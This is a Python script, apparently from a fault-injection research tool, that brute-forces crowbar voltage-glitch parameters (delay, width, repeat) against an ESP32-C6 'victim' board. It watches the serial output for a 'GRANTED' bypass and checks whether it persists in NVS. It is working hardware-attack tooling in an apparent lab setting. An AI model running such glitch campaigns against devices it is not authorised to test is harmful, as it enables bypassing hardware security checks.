#!/usr/bin/env python3
"""3-axis brute force on the C6 victim: delay × width × repeat.

Uses the on-device campaign executor (now propagating `repeat`) with the C6
in auto-trigger mode (`A`) so no host thread touches the scanner CDC.
Stops at the first GRANTED seen on the C6 UART or persisted in NVS.
"""
from __future__ import annotations

import json
import sys
import threading
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "src"))

import serial  # noqa: E402
import faultycat as fc  # noqa: E402


def main() -> None:
    cat = fc.connect()
    cb = cat.crowbar
    try:
        cb.disarm()
    except Exception:  # noqa: BLE001
        pass

    ser = serial.Serial("/dev/ttyUSB0", 115200, timeout=0.2)
    ser.dtr = False
    ser.rts = False
    time.sleep(1.0)
    ser.reset_input_buffer()
    ser.write(b"S1000\n")
    time.sleep(0.08)
    ser.write(b"A\n")
    time.sleep(0.08)
    ser.reset_input_buffer()

    stop = threading.Event()
    buf = {"data": ""}

    def reader() -> None:
        while not stop.is_set():
            if ser.in_waiting:
                buf["data"] += ser.read(ser.in_waiting).decode("utf-8", "replace")
            else:
                time.sleep(0.005)

    t = threading.Thread(target=reader, daemon=True)
    t.start()

    out = Path("runs/esp32c6-brute3d.jsonl")
    out.parent.mkdir(parents=True, exist_ok=True)
    found = False
    try:
        with out.open("w") as fh:
            for rep in (1, 2, 4, 8):
                if found:
                    break
                cb.trigger = fc.CrowbarTrigger.EXT_RISING
                cb.output = fc.CrowbarOutput.HP
                cb.delay_us = 0
                cb.width_ns = 1000
                cb.repeat = rep
                camp = cat.campaign("crowbar").configure(
                    delay=(0, 40, 2), width=(1000, 10000, 250),
                    power=(2, 2, 0), settle_ms=30,
                )
                print(f"brute3d repeat={rep} start", flush=True)
                results = camp.run(progress=False)
                for r in results:
                    fh.write(json.dumps({**vars(r), "repeat": rep}, default=str) + "\n")
                fh.flush()
                text = buf["data"]
                print(f"repeat={rep}: steps={len(results)} "
                      f"GRANTED={'GRANTED' in text} DENIED={text.count('DENIED')} "
                      f"BOOT={text.count('BOOT')}", flush=True)
                if "GRANTED" in text:
                    found = True
                    print("BYPASS en UART", flush=True)
    finally:
        stop.set()
        t.join(timeout=1)
        ser.write(b"A\n")  # auto off
        time.sleep(0.05)

    # NVS latch survives a reset
    ser.reset_input_buffer()
    cat.target_reset(0, 10)
    time.sleep(1.5)
    boot = ser.read_all().decode("utf-8", "replace")
    print(f"NVS latch GRANTED?: {'GRANTED' in boot}", flush=True)

    ser.close()
    cat.close()


if __name__ == "__main__":
    main()
